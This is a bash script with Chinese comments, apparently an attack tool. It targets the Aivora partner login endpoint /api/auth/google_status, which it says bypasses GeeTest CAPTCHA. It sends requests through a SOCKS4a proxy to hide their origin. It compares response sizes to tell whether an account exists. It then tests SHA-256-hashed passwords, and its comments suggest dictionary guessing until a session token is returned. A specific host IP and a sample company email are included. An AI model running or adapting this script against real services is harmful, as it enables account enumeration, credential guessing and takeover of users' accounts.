#!/usr/bin/env bash
# Aivora Partner /api/auth/google_status —— GeeTest v4 被旁路的「账号存在性 + 口令正确性」双预言机
# 用法: bash aivora_google_status_oracle.sh <HOST_IP> <SOCKS4A_EXIT> <ACCOUNT> [PASSWORD]
#   例: bash aivora_google_status_oracle.sh 104.166.162.40 68.71.247.130:4145 kent@aivora.com 'Test@123456'
# 说明: password 字段要求明文口令的 sha256 十六进制小写串，脚本内自动计算。
set -u
IP="${1:?usage: $0 <HOST_IP> <SOCKS4A_EXIT> <ACCOUNT> [PASSWORD]}"
EXIT="${2:?missing socks exit host:port}"
ACC="${3:?missing account}"
PASS="${4:-zzq_$(date +%s)_wrong}"
SHA=$(printf '%s' "$PASS" | sha256sum | cut -d' ' -f1)

H=partners.aivora.com
CURL=(curl -sS -k -m 40 --noproxy '*' -x "socks4a://${EXIT}" --resolve "${H}:443:${IP}"
      -H "Host: ${H}" -H 'Content-Type: application/json' -H 'platform: ANDROID')

req() { # $1=body
  "${CURL[@]}" -o /tmp/gs.body -w '%{http_code} %{size_download}\n' \
    -X POST "https://${H}/api/auth/google_status" --data-binary "$1"
  cat /tmp/gs.body; echo
}

echo "=== [1] 空体：证明端点不要 GeeTest ==="
req '{}'
echo "期望 200 / 62B  {\"code\":10002,\"msg\":\"UserNameOrPasswordNull\"}"

sleep 4
echo "=== [2] 阴性锚：不存在的账号 ==="
req "{\"account\":\"zzq_nope_$(date +%s)@example.invalid\",\"password\":\"${SHA}\"}"
echo "期望 200 / 50B  {\"msg\":\"UserNotExist\",\"code\":500,\"detailMsg\":null}"

sleep 4
echo "=== [3] 待测账号：79B=存在 / 50B=不存在 ==="
req "{\"account\":\"${ACC}\",\"password\":\"${SHA}\"}"
echo "79B UserPasswordError(code=10003) -> 账号存在（继续换字典试口令）"
echo "50B UserNotExist(code=500)        -> 账号不存在"
echo "200 且回 data/token               -> 口令命中，会话到手"